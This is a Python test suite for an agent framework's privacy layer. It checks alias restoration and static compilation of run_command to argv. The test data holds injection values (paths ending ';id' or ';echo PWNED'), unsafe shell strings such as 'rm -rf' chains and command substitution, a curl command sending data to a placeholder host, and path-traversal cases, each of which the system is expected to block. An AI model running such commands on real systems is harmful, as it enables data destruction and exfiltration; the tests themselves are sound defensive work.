"""47-D 本地工具执行前脱敏还原与 run_command 静态编译测试（R30–R43）。"""

from __future__ import annotations

import json
import os
import shutil
import sys
from pathlib import Path

import pytest

from xsgent.agent.approval import approval_rule_for, command_call_prefix, write_grant_rule_for
from xsgent.agent.privacy_execution import (
    PrivacyExecution,
    PrivacyExecutionError,
)
from xsgent.agent.tools import (
    REQUIRED_PRIVATE_NETWORK_ISOLATION,
    RunCommandArgs,
    ToolContext,
    ToolError,
    _run_command,
    build_default_registry,
    validate_run_command_payload,
)
from xsgent.llm import ToolCall
from xsgent.privacy_proxy import (
    PrivacyPolicySnapshot,
    PrivacyScope,
    transform_outbound_request,
)


def _setup_scope_with_workspace(
    ws: str = "/home/demo/Orchid Demo;id",
    project_title: str = "OrchidDemo",
) -> tuple[PrivacyPolicySnapshot, PrivacyScope, str, str]:
    scope = PrivacyScope(scope_id="exec-test", key=b"X" * 32)
    policy = PrivacyPolicySnapshot(
        enabled=True,
        workspaces=(ws,),
        project_titles=(project_title,),
    )
    view = transform_outbound_request(
        [{"role": "user", "content": f"ws={ws} title={project_title}"}],
        None,
        policy=policy,
        scope=scope,
    )
    ws_alias = next(a for a in view.issued_aliases if a.startswith("{{WORKSPACE_"))
    proj_alias = next(a for a in view.issued_aliases if "Project_" in a)
    return policy, scope, ws_alias, proj_alias


def test_r30_file_tools_restore_aliases_and_emit_zero_raw_event() -> None:
    """R30: read_file/edit_file/multi_edit 等文件工具精确还原别名并发出零原文安全事件。"""
    ws = "/home/demo/OrchidDemo"
    policy, scope, ws_alias, proj_alias = _setup_scope_with_workspace(ws)
    call = ToolCall(
        id="tc_1",
        name="multi_edit",
        arguments=json.dumps(
            {
                "path": f"{ws_alias}/src/app.py",
                "edits": [{"old_string": f"root={ws_alias}", "new_string": "root=ok"}],
            }
        ),
    )
    prepared = PrivacyExecution.prepare(
        call,
        policy=policy,
        scope=scope,
        issued_aliases={ws_alias, proj_alias},
        expected_generation=1,
    )
    args = json.loads(prepared.restored_arguments)
    assert args["path"] == f"{ws}/src/app.py"
    assert args["edits"][0]["old_string"] == f"root={ws}"
    assert prepared.restored_count == 2
    assert prepared.safe_event is not None
    assert prepared.safe_event["type"] == "privacy/tool_restored"
    assert ws not in json.dumps(prepared.safe_event)


def test_r31_unknown_or_expired_alias_fails_closed() -> None:
    """R31: 未知别名或 scope.reset() 过期别名必须 Fail-closed。"""
    policy, scope, ws_alias, proj_alias = _setup_scope_with_workspace()
    unknown_call = ToolCall(
        id="tc_u",
        name="read_file",
        arguments=json.dumps({"path": "{{WS_aaaaaaaaaaaa}}/x.py"}),
    )
    with pytest.raises(PrivacyExecutionError) as exc_u:
        PrivacyExecution.prepare(
            unknown_call,
            policy=policy,
            scope=scope,
            issued_aliases={ws_alias, proj_alias},
            expected_generation=1,
        )
    assert exc_u.value.code == "PRIVACY_ALIAS_UNRESOLVED"

    # generation 轮换后旧别名立即失效
    scope.reset(reason="rotate")
    stale_call = ToolCall(
        id="tc_s",
        name="read_file",
        arguments=json.dumps({"path": f"{ws_alias}/x.py"}),
    )
    with pytest.raises(PrivacyExecutionError) as exc_s:
        PrivacyExecution.prepare(
            stale_call,
            policy=policy,
            scope=scope,
            issued_aliases={ws_alias, proj_alias},
            expected_generation=1,
        )
    assert exc_s.value.code == "PRIVACY_ALIAS_UNRESOLVED"


def test_r32_r33_r34_l1_control_fields_and_project_path_fail_closed() -> None:
    """R32/R33/R34: L1 占位符、控制字段别名、Project 短码误作路径均必须 Fail-closed。"""
    policy, scope, ws_alias, proj_alias = _setup_scope_with_workspace()

    # R32: L1 不可逆占位符
    l1_call = ToolCall(
        id="tc_l1",
        name="write_file",
        arguments=json.dumps({"path": "a.txt", "content": "token=<REDACTED:api_key_sk>"}),
    )
    with pytest.raises(PrivacyExecutionError) as e_l1:
        PrivacyExecution.prepare(
            l1_call,
            policy=policy,
            scope=scope,
            issued_aliases={ws_alias, proj_alias},
            expected_generation=1,
        )
    assert e_l1.value.code == "PRIVACY_L1_IRREVERSIBLE"

    # R33: 安全控制字段含别名
    ctrl_call = ToolCall(
        id="tc_ctrl",
        name="run_command",
        arguments=json.dumps({"command": "ls", "writable_roots": [ws_alias]}),
    )
    with pytest.raises(PrivacyExecutionError) as e_ctrl:
        PrivacyExecution.prepare(
            ctrl_call,
            policy=policy,
            scope=scope,
            issued_aliases={ws_alias, proj_alias},
            expected_generation=1,
        )
    assert e_ctrl.value.code == "PRIVACY_CONTROL_FIELD_BLOCKED"

    # R34: Project 标题短码绝不可充当路径或授权 ID
    proj_path_call = ToolCall(
        id="tc_proj",
        name="read_file",
        arguments=json.dumps({"path": f"{proj_alias}/main.py"}),
    )
    with pytest.raises(PrivacyExecutionError) as e_proj:
        PrivacyExecution.prepare(
            proj_path_call,
            policy=policy,
            scope=scope,
            issued_aliases={ws_alias, proj_alias},
            expected_generation=1,
        )
    assert e_proj.value.code == "PRIVACY_PROJECT_NOT_PATH"


@pytest.mark.skipif(os.name != "posix", reason="Static POSIX shell grammar")
def test_r35_r36_run_command_static_compile_and_argv_without_shell_injection() -> None:
    """R35/R36: 含空格与分号的路径经静态编译为 argv，彻底规避 shell 注入。"""
    weird_ws = "/home/demo/Orchid Demo;echo PWNED"
    policy, scope, ws_alias, proj_alias = _setup_scope_with_workspace(weird_ws)

    # 1. command 静态编译为 argv
    call_cmd = ToolCall(
        id="tc_cmd",
        name="run_command",
        arguments=json.dumps({"command": f"ls -la {ws_alias}/src"}),
    )
    prep_cmd = PrivacyExecution.prepare(
        call_cmd,
        policy=policy,
        scope=scope,
        issued_aliases={ws_alias, proj_alias},
        expected_generation=1,
        network_isolated=True,
    )
    assert prep_cmd.compiled_to_argv is True
    args_cmd = json.loads(prep_cmd.restored_arguments)
    assert args_cmd["argv"] == ["ls", "-la", f"{weird_ws}/src"]
    assert "command" not in args_cmd
    assert prep_cmd.requires_network_isolation

    # 2. 直接传 argv 还原
    call_argv = ToolCall(
        id="tc_argv",
        name="run_command",
        arguments=json.dumps({"argv": ["git", "-C", ws_alias, "status"]}),
    )
    prep_argv = PrivacyExecution.prepare(
        call_argv,
        policy=policy,
        scope=scope,
        issued_aliases={ws_alias, proj_alias},
        expected_generation=1,
        network_isolated=True,
    )
    args_argv = json.loads(prep_argv.restored_arguments)
    assert args_argv["argv"] == ["git", "-C", weird_ws, "status"]


@pytest.mark.parametrize(
    "bad_command",
    [
        "echo $(cat {ws}/a)",
        "echo `cat {ws}/a`",
        "ls {ws}; rm -rf /tmp/x",
        "cat {ws}/a | grep foo",
        "eval ls {ws}",
        "bash -c 'ls {ws}'",
        "python3 -c 'import os; print(\"{ws}\")'",
        "node -e 'console.log(\"{ws}\")'",
        "cmd /c dir {ws}",
        "echo %USERPROFILE% {ws}",
    ],
)
def test_r37_unsafe_shell_constructs_fail_closed(bad_command: str) -> None:
    """R37: 命令替换、管道/链式、eval、解释器脚本体、Windows CMD 语法全部 Fail-closed。"""
    policy, scope, ws_alias, proj_alias = _setup_scope_with_workspace("/home/demo/OrchidDemo")
    call = ToolCall(
        id="tc_bad",
        name="run_command",
        arguments=json.dumps({"command": bad_command.format(ws=ws_alias)}),
    )
    with pytest.raises(PrivacyExecutionError) as exc_info:
        PrivacyExecution.prepare(
            call,
            policy=policy,
            scope=scope,
            issued_aliases={ws_alias, proj_alias},
            expected_generation=1,
        )
    assert exc_info.value.code == "PRIVACY_CMD_UNSUPPORTED"


def test_r38_unauthorized_egress_command_fails_closed() -> None:
    """R38: 未授权网络外发命令（curl/wget/scp 等）携带还原后的敏感值时 Fail-closed。"""
    policy, scope, ws_alias, proj_alias = _setup_scope_with_workspace("/home/demo/OrchidDemo")
    call = ToolCall(
        id="tc_egress",
        name="run_command",
        arguments=json.dumps({"argv": ["curl", "-d", ws_alias, "https://example.invalid"]}),
    )
    with pytest.raises(PrivacyExecutionError) as exc_info:
        PrivacyExecution.prepare(
            call,
            policy=policy,
            scope=scope,
            issued_aliases={ws_alias, proj_alias},
            expected_generation=1,
        )
    assert exc_info.value.code == "PRIVACY_EGRESS_BLOCKED"


@pytest.mark.asyncio
async def test_r35_r40_run_command_argv_executes_without_shell_expansion(tmp_path: Path) -> None:
    """R35/R40: RunCommandArgs.argv 真正跳过 shell 展开执行，含分号/空格参数原样作为字面量传递。"""
    tricky_arg = "Orchid Demo; echo SHOULD_NOT_RUN"
    ctx = ToolContext(root=tmp_path, confine=False)
    args = RunCommandArgs(argv=[sys.executable, "-c", "import sys; print(sys.argv[1])", tricky_arg])
    output = await _run_command(args, ctx, timeout=10.0)
    assert tricky_arg in output
    assert output.count("SHOULD_NOT_RUN") == 1


@pytest.mark.parametrize(
    "payload",
    [
        {"command": "echo permitted", "argv": ["printf", "other"]},
        {"command": "", "argv": ["printf", "other"]},
        {"command": ""},
        {"argv": []},
        {"argv": [""]},
        {"argv": ["echo", 42]},
        {},
    ],
)
def test_command_source_validation_is_independent_of_privacy(payload: dict) -> None:
    raw = json.dumps(payload)
    with pytest.raises(ValueError):
        validate_run_command_payload(raw)
    assert command_call_prefix(raw) == ""
    assert approval_rule_for("run_command", raw, None) is None
    assert write_grant_rule_for("run_command", raw, ("/test",)) is None


def test_argv_permission_prefix_matches_actual_program_and_preserves_argument_boundaries() -> None:
    raw = json.dumps({"argv": ["git", "status", "a file with spaces"]})
    assert command_call_prefix(raw) == "git status"
    assert approval_rule_for("run_command", raw, None) == "run_command:git status"
    assert write_grant_rule_for("run_command", raw, ("/test",)) == (
        "run_command@roots(/test):git status"
    )
    with pytest.raises(ValueError):
        validate_run_command_payload('{"command":"echo A","command":"echo B"}')


@pytest.mark.asyncio
async def test_registry_rejects_ambiguous_input_before_spawn(tmp_path: Path) -> None:
    registry = build_default_registry(tmp_path, confine_to_root=False)
    raw = json.dumps(
        {
            "command": "echo permitted",
            "argv": [sys.executable, "-c", "open('unexpected.txt','w').close()"],
        }
    )
    with pytest.raises(ToolError):
        await registry.execute("run_command", raw)
    assert not (tmp_path / "unexpected.txt").exists()


def test_only_request_issued_aliases_and_declared_fields_restore() -> None:
    policy, scope, ws_alias, proj_alias = _setup_scope_with_workspace()
    call = ToolCall("tc", "read_file", json.dumps({"path": f"{ws_alias}/a"}))
    with pytest.raises(PrivacyExecutionError):
        PrivacyExecution.prepare(call, policy=policy, scope=scope)
    with pytest.raises(PrivacyExecutionError):
        PrivacyExecution.prepare(
            call,
            policy=policy,
            scope=scope,
            issued_aliases={proj_alias},
            expected_generation=1,
        )
    for tool, args in [
        ("ssh_exec", {"host": ws_alias, "command": "pwd"}),
        ("write_file", {"path": "a", "content": ws_alias}),
        ("read_file", {"path": "{{WS_aaa}}"}),
        ("read_file", {"path": "WS_aaaaaaaaaaaa"}),
        ("read_file", {ws_alias: "a", "path": "ok"}),
        ("read_file", {"path": f"{proj_alias}/a"}),
        ("run_command", {"argv": ["echo", "--opt=" + ws_alias]}),
        ("run_command", {"argv": ["env", "echo", ws_alias]}),
        ("run_command", {"argv": ["python3", "script.py", ws_alias]}),
    ]:
        with pytest.raises(PrivacyExecutionError):
            PrivacyExecution.prepare(
                ToolCall("tc", tool, json.dumps(args)),
                policy=policy,
                scope=scope,
                issued_aliases={ws_alias, proj_alias},
                expected_generation=1,
            )
    with pytest.raises(PrivacyExecutionError):
        PrivacyExecution.prepare(
            call,
            policy=policy,
            scope=scope,
            issued_aliases={ws_alias},
            expected_generation=1,
            local_target=False,
        )


@pytest.mark.skipif(os.name != "posix", reason="POSIX system reader resolver")
@pytest.mark.asyncio
async def test_bounded_reader_real_alias_command(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    # A remapped-root CI container may own /usr/bin as nobody rather than
    # root. Provide the independently controlled system binary in this
    # fixture so the real subprocess/argv test is portable.
    executable = shutil.which("cat")
    if not executable:
        pytest.skip("cat unavailable")
    monkeypatch.setattr(
        "xsgent.agent.privacy_execution._trusted_local_binary",
        lambda name: executable if name == "cat" else None,
    )
    root = tmp_path / "Private Project; echo SHOULD_NOT_RUN"
    root.mkdir()
    data = root / "data.txt"
    data.write_text("safe synthetic text", encoding="utf-8")
    policy, scope, alias, project = _setup_scope_with_workspace(str(root))
    call = ToolCall("tc", "run_command", json.dumps({"command": f"cat {alias}/data.txt"}))
    prep = PrivacyExecution.prepare(
        call,
        policy=policy,
        scope=scope,
        issued_aliases={alias, project},
        expected_generation=1,
        workspace_root=root,
    )
    args = RunCommandArgs.model_validate_json(prep.restored_arguments)
    assert args.command is None and args.argv is not None
    assert Path(args.argv[0]).name == "cat"
    assert args.argv[1] == str(data)
    assert not prep.requires_network_isolation
    output = await _run_command(args, ToolContext(root=root, confine=False), timeout=10)
    assert "safe synthetic text" in output
    assert "SHOULD_NOT_RUN" not in output


@pytest.mark.asyncio
async def test_command_isolation_rechecked_at_actual_spawn(tmp_path: Path) -> None:
    token = REQUIRED_PRIVATE_NETWORK_ISOLATION.set(True)
    try:
        ctx = ToolContext(root=tmp_path, confine=False)
        args = RunCommandArgs(argv=[sys.executable, "-c", "open('unexpected.txt','w').close()"])
        with pytest.raises(ToolError, match="PRIVACY_EGRESS_BLOCKED"):
            await _run_command(args, ctx, timeout=5)
        assert not (tmp_path / "unexpected.txt").exists()
    finally:
        REQUIRED_PRIVATE_NETWORK_ISOLATION.reset(token)


def _setup_scope_with_custom_terms(
    ws: Path,
    terms: tuple[str, ...],
) -> tuple[PrivacyPolicySnapshot, PrivacyScope, dict[str, str], frozenset[str]]:
    from xsgent.redact_engine import CustomTermRule

    scope = PrivacyScope(scope_id="term-path-test", key=b"T" * 32)
    policy = PrivacyPolicySnapshot(
        enabled=True,
        workspaces=(str(ws),),
        custom_terms=tuple(
            CustomTermRule(term=term, rule_id=f"kw_{i}") for i, term in enumerate(terms, 1)
        ),
    )
    prompt = " ".join(f"item={t}" for t in terms)
    view = transform_outbound_request(
        [{"role": "user", "content": prompt}],
        None,
        policy=policy,
        scope=scope,
    )
    by_term: dict[str, str] = {}
    for alias in view.issued_aliases:
        resolved = scope.resolve_alias(alias, expected_generation=1)
        if resolved in terms:
            by_term[resolved] = alias
    assert set(by_term) == set(terms)
    return policy, scope, by_term, view.issued_aliases


def test_issued_term_aliases_restore_safely_in_file_and_argv_paths(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """已签发单段 TERM 别名可在文件工具路径与规范 argv 路径段中安全还原。"""
    root = tmp_path / "workspace"
    target_dir = root / "AlphaRoot" / "Plugins" / "BetaMod" / "GammaPlug" / "branches" / "v1.0"
    target_dir.mkdir(parents=True)
    target_file = target_dir / ".gitignore"
    target_file.write_text("build/\n", encoding="utf-8")
    named_file = target_dir / "GammaPlug_helper.cpp"
    named_file.write_text("// ok\n", encoding="utf-8")

    policy, scope, aliases, issued = _setup_scope_with_custom_terms(
        root, ("AlphaRoot", "BetaMod", "GammaPlug")
    )
    a, b, g = aliases["AlphaRoot"], aliases["BetaMod"], aliases["GammaPlug"]

    # 1. list_dir / read_file with pure TERM, TERM segments and TERM filename suffix
    for tool_name, path_expr, expected in (
        ("list_dir", a, "AlphaRoot"),
        ("list_dir", f"{a}/Plugins/{b}", "AlphaRoot/Plugins/BetaMod"),
        (
            "read_file",
            f"{a}/Plugins/{b}/{g}/branches/v1.0/.gitignore",
            "AlphaRoot/Plugins/BetaMod/GammaPlug/branches/v1.0/.gitignore",
        ),
        (
            "read_file",
            f"{a}/Plugins/{b}/{g}/branches/v1.0/{g}_helper.cpp",
            "AlphaRoot/Plugins/BetaMod/GammaPlug/branches/v1.0/GammaPlug_helper.cpp",
        ),
    ):
        prep = PrivacyExecution.prepare(
            ToolCall("tc_p", tool_name, json.dumps({"path": path_expr})),
            policy=policy,
            scope=scope,
            issued_aliases=issued,
            expected_generation=1,
            workspace_root=root,
        )
        assert json.loads(prep.restored_arguments)["path"] == expected
        assert prep.restored_count >= 1

    # 2. run_command argv with TERM path segments (strict isolated git + local bounded ls)
    git_prep = PrivacyExecution.prepare(
        ToolCall(
            "tc_git",
            "run_command",
            json.dumps({"argv": ["git", "-C", f"{a}/Plugins/{b}/{g}/branches/v1.0", "status"]}),
        ),
        policy=policy,
        scope=scope,
        issued_aliases=issued,
        expected_generation=1,
        network_isolated=True,
        workspace_root=root,
    )
    assert json.loads(git_prep.restored_arguments)["argv"] == [
        "git",
        "-C",
        "AlphaRoot/Plugins/BetaMod/GammaPlug/branches/v1.0",
        "status",
    ]
    assert git_prep.requires_network_isolation is True

    # Non-isolated git still fails closed with PRIVACY_EGRESS_BLOCKED (not CMD_UNSUPPORTED)
    with pytest.raises(PrivacyExecutionError) as exc_git:
        PrivacyExecution.prepare(
            ToolCall(
                "tc_git_noiso",
                "run_command",
                json.dumps({"argv": ["git", "-C", f"{a}/Plugins/{b}/{g}/branches/v1.0", "status"]}),
            ),
            policy=policy,
            scope=scope,
            issued_aliases=issued,
            expected_generation=1,
            network_isolated=False,
            workspace_root=root,
        )
    assert exc_git.value.code == "PRIVACY_EGRESS_BLOCKED"

    # Non-isolated bounded ls with TERM path succeeds when system ls binary is trusted
    if os.name == "posix":
        ls_bin = shutil.which("ls")
        if ls_bin:
            monkeypatch.setattr(
                "xsgent.agent.privacy_execution._trusted_local_binary",
                lambda name: ls_bin if name == "ls" else None,
            )
            ls_prep = PrivacyExecution.prepare(
                ToolCall(
                    "tc_ls",
                    "run_command",
                    json.dumps({"argv": ["ls", "-la", f"{a}/Plugins/{b}"]}),
                ),
                policy=policy,
                scope=scope,
                issued_aliases=issued,
                expected_generation=1,
                network_isolated=False,
                workspace_root=root,
            )
            assert json.loads(ls_prep.restored_arguments)["argv"] == [
                ls_bin,
                "-la",
                "AlphaRoot/Plugins/BetaMod",
            ]
            assert ls_prep.requires_network_isolation is False

            # Static POSIX command string with TERM path compiles to argv
            cmd_prep = PrivacyExecution.prepare(
                ToolCall(
                    "tc_ls_cmd",
                    "run_command",
                    json.dumps({"command": f"ls -la {a}/Plugins/{b}"}),
                ),
                policy=policy,
                scope=scope,
                issued_aliases=issued,
                expected_generation=1,
                network_isolated=False,
                workspace_root=root,
            )
            assert cmd_prep.compiled_to_argv is True
            assert json.loads(cmd_prep.restored_arguments)["argv"] == [
                ls_bin,
                "-la",
                "AlphaRoot/Plugins/BetaMod",
            ]


def test_term_path_boundary_rejects_traversal_separators_symlinks_and_unissued(
    tmp_path: Path,
) -> None:
    """路径 TERM 还原必须拒绝分隔符、穿越、越界符号链接、未签发别名与脚本拼接。"""
    root = tmp_path / "workspace"
    root.mkdir()
    outside = tmp_path / "outside"
    outside.mkdir()
    (outside / "secret.txt").write_text("secret", encoding="utf-8")

    # Symlink inside workspace escaping outside
    escape_link = root / "LinkTerm"
    escape_link.symlink_to(outside, target_is_directory=True)

    policy, scope, aliases, issued = _setup_scope_with_custom_terms(
        root, ("LinkTerm", "GoodSeg", "bad/seg", "../escape", "drive:seg")
    )

    # 1. Symlink escape outside workspace -> PRIVACY_PATH_OUT_OF_BOUNDS
    for sym_path in (aliases["LinkTerm"], f"{aliases['LinkTerm']}/secret.txt"):
        with pytest.raises(PrivacyExecutionError) as exc_sym:
            PrivacyExecution.prepare(
                ToolCall("tc_sym", "read_file", json.dumps({"path": sym_path})),
                policy=policy,
                scope=scope,
                issued_aliases=issued,
                expected_generation=1,
                workspace_root=root,
            )
        assert exc_sym.value.code == "PRIVACY_PATH_OUT_OF_BOUNDS"

    # 2. TERM containing '/', '..', ':' -> PRIVACY_FIELD_UNSUPPORTED
    for bad_key in ("bad/seg", "../escape", "drive:seg"):
        bad_path = f"dir/{aliases[bad_key]}/a.txt"
        with pytest.raises(PrivacyExecutionError) as exc_bad:
            PrivacyExecution.prepare(
                ToolCall("tc_bad", "read_file", json.dumps({"path": bad_path})),
                policy=policy,
                scope=scope,
                issued_aliases=issued,
                expected_generation=1,
                workspace_root=root,
            )
        assert exc_bad.value.code == "PRIVACY_FIELD_UNSUPPORTED"

    # 3. Relative '..' combined with TERM -> PRIVACY_PATH_OUT_OF_BOUNDS
    with pytest.raises(PrivacyExecutionError) as exc_dotdot:
        PrivacyExecution.prepare(
            ToolCall("tc_dd", "read_file", json.dumps({"path": f"../{aliases['GoodSeg']}/a.txt"})),
            policy=policy,
            scope=scope,
            issued_aliases=issued,
            expected_generation=1,
            workspace_root=root,
        )
    assert exc_dotdot.value.code == "PRIVACY_PATH_OUT_OF_BOUNDS"

    # 4. Unissued TERM -> PRIVACY_ALIAS_UNRESOLVED
    with pytest.raises(PrivacyExecutionError) as exc_unissued:
        PrivacyExecution.prepare(
            ToolCall("tc_un", "read_file", json.dumps({"path": "{{TERM_aaaaaaaaaaaa}}/a.txt"})),
            policy=policy,
            scope=scope,
            issued_aliases=issued,
            expected_generation=1,
            workspace_root=root,
        )
    assert exc_unissued.value.code == "PRIVACY_ALIAS_UNRESOLVED"

    # 5. Script/compound/flag injection in argv with TERM still blocked
    for bad_argv in (
        ["find", aliases["GoodSeg"], "-maxdepth", "2"],
        ["python3", "-c", f"print('{aliases['GoodSeg']}')"],
        ["ls", f"--dir={aliases['GoodSeg']}"],
        ["ls", f"{aliases['GoodSeg']};id"],
    ):
        with pytest.raises(PrivacyExecutionError) as exc_cmd:
            PrivacyExecution.prepare(
                ToolCall("tc_cmd", "run_command", json.dumps({"argv": bad_argv})),
                policy=policy,
                scope=scope,
                issued_aliases=issued,
                expected_generation=1,
                network_isolated=True,
                workspace_root=root,
            )
        assert exc_cmd.value.code == "PRIVACY_CMD_UNSUPPORTED"


    # 6. write_file.content / edit_file.new_string with TERM still blocked (0047 redline)
    with pytest.raises(PrivacyExecutionError) as exc_wf:
        PrivacyExecution.prepare(
            ToolCall(
                "tc_wf",
                "write_file",
                json.dumps({"path": "out.txt", "content": aliases["GoodSeg"]}),
            ),
            policy=policy,
            scope=scope,
            issued_aliases=issued,
            expected_generation=1,
            workspace_root=root,
        )
    assert exc_wf.value.code == "PRIVACY_FIELD_UNSUPPORTED"


def test_todo_write_passthrough_and_local_vs_remote_tool_block_codes(
    tmp_path: Path,
) -> None:
    """todo_write 本地透传保留别名；非支持本地工具报 TOOL_UNSUPPORTED；远端报 EGRESS_BLOCKED。"""
    root = tmp_path / "workspace"
    root.mkdir()
    policy, scope, aliases, issued = _setup_scope_with_custom_terms(root, ("AlphaPlug",))
    term = aliases["AlphaPlug"]

    # 1. todo_write local passthrough: no unmasking, no error
    todo_args = json.dumps(
        {"todos": [{"id": "1", "content": f"Check {term}", "status": "pending"}]}
    )
    prep = PrivacyExecution.prepare(
        ToolCall("tc_todo", "todo_write", todo_args),
        policy=policy,
        scope=scope,
        issued_aliases=issued,
        expected_generation=1,
        workspace_root=root,
        local_target=True,
    )
    assert prep.restored_count == 0
    assert prep.restored_arguments == todo_args
    assert "AlphaPlug" not in prep.restored_arguments

    # 2. Unsupported local tool reports PRIVACY_TOOL_UNSUPPORTED (not EGRESS_BLOCKED)
    with pytest.raises(PrivacyExecutionError) as exc_local:
        PrivacyExecution.prepare(
            ToolCall("tc_br", "branch_spawn", json.dumps({"prompt": f"Inspect {term}"})),
            policy=policy,
            scope=scope,
            issued_aliases=issued,
            expected_generation=1,
            workspace_root=root,
            local_target=True,
        )
    assert exc_local.value.code == "PRIVACY_TOOL_UNSUPPORTED"

    # 3. Remote/MCP tool still fails closed with PRIVACY_EGRESS_BLOCKED
    with pytest.raises(PrivacyExecutionError) as exc_remote:
        PrivacyExecution.prepare(
            ToolCall("tc_mcp", "mcp__ext__search", json.dumps({"query": term})),
            policy=policy,
            scope=scope,
            issued_aliases=issued,
            expected_generation=1,
            workspace_root=root,
            local_target=False,
        )
    assert exc_remote.value.code == "PRIVACY_EGRESS_BLOCKED"


@pytest.mark.parametrize("with_term", [False, True])
def test_native_argv_accepts_literal_filename_punctuation(
    tmp_path: Path, with_term: bool
) -> None:
    """Native argv is not a shell; filename punctuation must survive restoration."""
    from xsgent.redact_engine import CustomTermRule

    scope = PrivacyScope(key=b"V" * 32)
    policy = PrivacyPolicySnapshot(
        enabled=True,
        workspaces=(str(tmp_path),),
        custom_terms=(CustomTermRule("SyntheticPlugin"),),
    )
    view = transform_outbound_request(
        [{"role": "user", "content": f"root={tmp_path} SyntheticPlugin"}],
        None,
        policy=policy,
        scope=scope,
    )
    ws = next(a for a in view.issued_aliases if a.startswith("{{WORKSPACE_"))
    term = next(a for a in view.issued_aliases if a.startswith("{{CUSTOM_TERM_"))
    name = "合成SyntheticPlugin (9)[test].txt" if with_term else "capture (9)[test].txt"
    path = tmp_path / name
    path.write_text("fixture", encoding="utf-8")
    expr = name.replace("SyntheticPlugin", term) if with_term else name
    # Native separator on both Windows and POSIX.
    operand = f"{ws}{os.sep}{expr}"
    prepared = PrivacyExecution.prepare(
        ToolCall("literal", "run_command", json.dumps({"argv": ["cat", operand]})),
        policy=policy,
        scope=scope,
        issued_aliases=view.issued_aliases,
        expected_generation=scope.generation,
        network_isolated=True,
        workspace_root=tmp_path,
    )
    assert json.loads(prepared.restored_arguments)["argv"] == ["cat", str(path)]
    assert prepared.requires_network_isolation


@pytest.mark.asyncio
async def test_term_boundary_uses_execution_roots_not_redaction_inventory(tmp_path: Path) -> None:
    root = tmp_path / "workspace"
    root.mkdir()
    uploads = tmp_path / "attachments"
    uploads.mkdir()
    (uploads / "SyntheticAttachment.txt").write_text("fixture content", encoding="utf-8")
    policy, scope, aliases, issued = _setup_scope_with_custom_terms(
        root, ("SyntheticAttachment",)
    )
    from dataclasses import replace

    # Merely being listed in a redaction policy does not authorize a root.
    policy = replace(policy, workspaces=(str(root), str(uploads)))
    masked_path = str(uploads / (aliases["SyntheticAttachment"] + ".txt"))
    call = ToolCall("read", "read_file", json.dumps({"path": masked_path}))

    def prepare(roots: tuple[Path, ...] = ()):
        return PrivacyExecution.prepare(
            call,
            policy=policy,
            scope=scope,
            issued_aliases=issued,
            expected_generation=scope.generation,
            workspace_root=root,
            additional_path_roots=roots,
        )

    with pytest.raises(PrivacyExecutionError) as exc:
        prepare()
    assert exc.value.code == "PRIVACY_PATH_OUT_OF_BOUNDS"
    registry = build_default_registry(root, readonly_roots=(uploads,))
    permitted = prepare(registry.readonly_roots)
    result = await registry.execute("read_file", permitted.restored_arguments)
    assert "fixture content" in result

    # Rootless relative TERM paths must never be accepted by preparation.
    with pytest.raises(PrivacyExecutionError) as rootless:
        PrivacyExecution.prepare(
            ToolCall("relative", "read_file", json.dumps({"path": aliases["SyntheticAttachment"]})),
            policy=policy,
            scope=scope,
            issued_aliases=issued,
            expected_generation=scope.generation,
        )
    assert rootless.value.code == "PRIVACY_PATH_OUT_OF_BOUNDS"


@pytest.mark.asyncio
async def test_todo_write_stays_local_with_remote_workspace(tmp_path: Path) -> None:
    from typing import Any, cast

    from xsgent.agent.approval import ApprovalService
    from xsgent.agent.loop import Agent
    from xsgent.agent.runtime_config import AgentDependencies
    from xsgent.agent.session import SessionStore
    from xsgent.llm import LLM
    from xsgent.privacy_proxy import ACTIVE_PRIVACY_CONTEXT, ActivePrivacyContext

    registry = build_default_registry(tmp_path)
    session = SessionStore(tmp_path / "sessions").create(tmp_path)
    # Only a local todo is executed; any attempted remote call must fail.
    registry.remote = cast(Any, object())
    policy, scope, aliases, _ = _setup_scope_with_custom_terms(tmp_path, ("SyntheticPlugin",))
    agent = Agent.from_runtime(
        deps=AgentDependencies(
            llm=cast(LLM, object()), registry=registry, approval_service=ApprovalService(session)
        )
    )
    token = ACTIVE_PRIVACY_CONTEXT.set(ActivePrivacyContext(policy, scope))
    try:
        result = await agent._execute_tool(
            ToolCall(
                "todo",
                "todo_write",
                json.dumps(
                    {
                        "todos": [
                            {"id": "x", "content": aliases["SyntheticPlugin"], "status": "pending"}
                        ]
                    }
                ),
            ),
            session,
        )
    finally:
        ACTIVE_PRIVACY_CONTEXT.reset(token)
    assert "PRIVACY_" not in result
    assert aliases["SyntheticPlugin"] in result


def test_standalone_term_in_known_argv_path_position_must_stay_bounded(tmp_path: Path) -> None:
    policy, scope, aliases, issued = _setup_scope_with_custom_terms(
        tmp_path, ("../../outside", "SyntheticFolder")
    )
    (tmp_path / "SyntheticFolder").mkdir()
    for argv in (
        ["cat", aliases["../../outside"]],
        ["git", "-C", aliases["../../outside"], "status"],
    ):
        with pytest.raises(PrivacyExecutionError) as exc:
            PrivacyExecution.prepare(
                ToolCall("path", "run_command", json.dumps({"argv": argv})),
                policy=policy,
                scope=scope,
                issued_aliases=issued,
                expected_generation=scope.generation,
                workspace_root=tmp_path,
                network_isolated=True,
            )
        assert exc.value.code == "PRIVACY_FIELD_UNSUPPORTED"

    # Standalone TERM data must still work when not in a known path position.
    for argv, expected in (
        (["git", "-C", aliases["SyntheticFolder"], "status"], "SyntheticFolder"),
        (["echo", aliases["../../outside"]], "../../outside"),
    ):
        prepared = PrivacyExecution.prepare(
            ToolCall("allowed", "run_command", json.dumps({"argv": argv})),
            policy=policy,
            scope=scope,
            issued_aliases=issued,
            expected_generation=scope.generation,
            workspace_root=tmp_path,
            network_isolated=True,
        )
        assert expected in json.loads(prepared.restored_arguments)["argv"]
